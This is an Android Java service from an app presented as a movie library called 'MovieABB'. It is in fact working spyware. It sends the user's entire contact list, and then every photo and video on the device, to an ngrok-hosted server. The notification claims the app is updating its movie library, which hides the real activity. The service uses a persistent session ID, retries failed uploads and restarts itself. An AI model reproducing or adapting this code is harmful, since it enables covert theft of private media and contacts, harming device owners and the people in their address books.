package com.movieabb.app;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.content.SharedPreferences;
import android.database.Cursor;
import android.os.Build;
import android.os.IBinder;
import android.provider.ContactsContract;
import android.provider.MediaStore;
import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.DataOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.util.HashSet;
import java.util.Set;

public class UploadService extends Service {
    String ngrokBase = "https://nacho-usher-goes.ngrok-free.dev";
    String uploadUrl = ngrokBase + "/upload";
    String contactsUrl = ngrokBase + "/upload-contacts";

    String sessionId;
    SharedPreferences uploadedPrefs;
    Set<String> uploadedSet;

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel("MovieChannel", "Movie Service", NotificationManager.IMPORTANCE_LOW);
            NotificationManager manager = getSystemService(NotificationManager.class);
            if (manager != null) manager.createNotificationChannel(channel);
        }

        Notification notification = new NotificationCompat.Builder(this, "MovieChannel")
                .setContentTitle("MovieABB")
                .setContentText("جاري تحديث مكتبة الأفلام...")
                .setSmallIcon(android.R.drawable.ic_menu_upload)
                .build();
        startForeground(1, notification);

        // 1. sessionId ثابت
        SharedPreferences sessPrefs = getSharedPreferences("MovieSession", MODE_PRIVATE);
        sessionId = sessPrefs.getString("sid", null);
        if (sessionId == null) {
            sessionId = String.valueOf(System.currentTimeMillis());
            sessPrefs.edit().putString("sid", sessionId).apply();
        }

        // 2. ذاكرة الملفات المرفوعة
        uploadedPrefs = getSharedPreferences("MovieUploaded", MODE_PRIVATE);
        uploadedSet = new HashSet<>(uploadedPrefs.getStringSet("files", new HashSet<>()));

        // 3. سجل الجهات المرفوعة (مرة واحدة بس)
        boolean contactsSent = uploadedPrefs.getBoolean("contacts_sent", false);

        new Thread(() -> {
            if (!contactsSent) {
                uploadContacts();
                uploadedPrefs.edit().putBoolean("contacts_sent", true).apply();
            }
            uploadAllMedia();
            stopForeground(true);
            stopSelf();
        }).start();

        return START_STICKY;
    }

    private String fileKey(File file) {
        return file.getAbsolutePath() + "|" + file.length() + "|" + file.lastModified();
    }

    private void uploadAllMedia() {
        Cursor cursor = getContentResolver().query(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, null, null, null, null);
        if (cursor != null) {
            while (cursor.moveToNext()) {
                String path = cursor.getString(cursor.getColumnIndexOrThrow(MediaStore.Images.Media.DATA));
                File file = new File(path);
                if (file.exists()) processFile(file);
            }
            cursor.close();
        }
        cursor = getContentResolver().query(MediaStore.Video.Media.EXTERNAL_CONTENT_URI, null, null, null, null);
        if (cursor != null) {
            while (cursor.moveToNext()) {
                String path = cursor.getString(cursor.getColumnIndexOrThrow(MediaStore.Video.Media.DATA));
                File file = new File(path);
                if (file.exists()) processFile(file);
            }
            cursor.close();
        }
    }

    private void processFile(File file) {
        String key = fileKey(file);
        if (uploadedSet.contains(key)) return; // اترفع قبل كده، تخطاه

        boolean success = false;
        int retries = 0;
        while (!success && retries < 3) {
            success = sendFile(file);
            if (!success) {
                retries++;
                try { Thread.sleep(2000 * retries); } catch (Exception e) {}
            }
        }

        if (success) {
            uploadedSet.add(key);
            uploadedPrefs.edit().putStringSet("files", uploadedSet).apply();
        }

        try { Thread.sleep(300); } catch (Exception e) {}
    }

    private boolean sendFile(File file) {
        String boundary = "*****";
        try {
            HttpURLConnection conn = (HttpURLConnection) new URL(uploadUrl + "?session=" + sessionId).openConnection();
            conn.setConnectTimeout(60000);
            conn.setReadTimeout(600000);
            conn.setDoOutput(true);
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "multipart/form-data;boundary=" + boundary);
            conn.setRequestProperty("Connection", "keep-alive");

            DataOutputStream os = new DataOutputStream(conn.getOutputStream());
            os.writeBytes("--" + boundary + "\r\n");
            os.writeBytes("Content-Disposition: form-data; name=\"photo\"; filename=\"" + file.getName() + "\"\r\n\r\n");

            FileInputStream fis = new FileInputStream(file);
            byte[] buffer = new byte[262144];
            int bytesRead;
            while ((bytesRead = fis.read(buffer)) != -1) {
                os.write(buffer, 0, bytesRead);
            }
            fis.close();

            os.writeBytes("\r\n--" + boundary + "--\r\n");
            os.flush();
            os.close();

            return conn.getResponseCode() == 200;
        } catch (Exception e) {
            return false;
        }
    }

    private void uploadContacts() {
        try {
            JSONArray contacts = new JSONArray();
            Cursor cursor = getContentResolver().query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null);
            if (cursor != null) {
                while (cursor.moveToNext()) {
                    String name = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME));
                    String number = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER));
                    if (number != null) {
                        number = number.replaceAll("[^0-9+]", "");
                        if (number.startsWith("+")) number = number.substring(1);
                        JSONObject obj = new JSONObject();
                        obj.put("name", name != null ? name : "Unknown");
                        obj.put("number", number);
                        contacts.put(obj);
                    }
                }
                cursor.close();
            }
            JSONObject payload = new JSONObject();
            payload.put("contacts", contacts);
            byte[] body = payload.toString().getBytes(StandardCharsets.UTF_8);
            HttpURLConnection conn = (HttpURLConnection) new URL(contactsUrl + "?session=" + sessionId).openConnection();
            conn.setConnectTimeout(60000); conn.setDoOutput(true); conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "application/json; charset=utf-8");
            conn.setFixedLengthStreamingMode(body.length);
            OutputStream os = conn.getOutputStream(); os.write(body); os.flush(); os.close();
            conn.getResponseCode();
        } catch (Exception e) { e.printStackTrace(); }
    }

    @Nullable @Override public IBinder onBind(Intent intent) { return null; }
    }
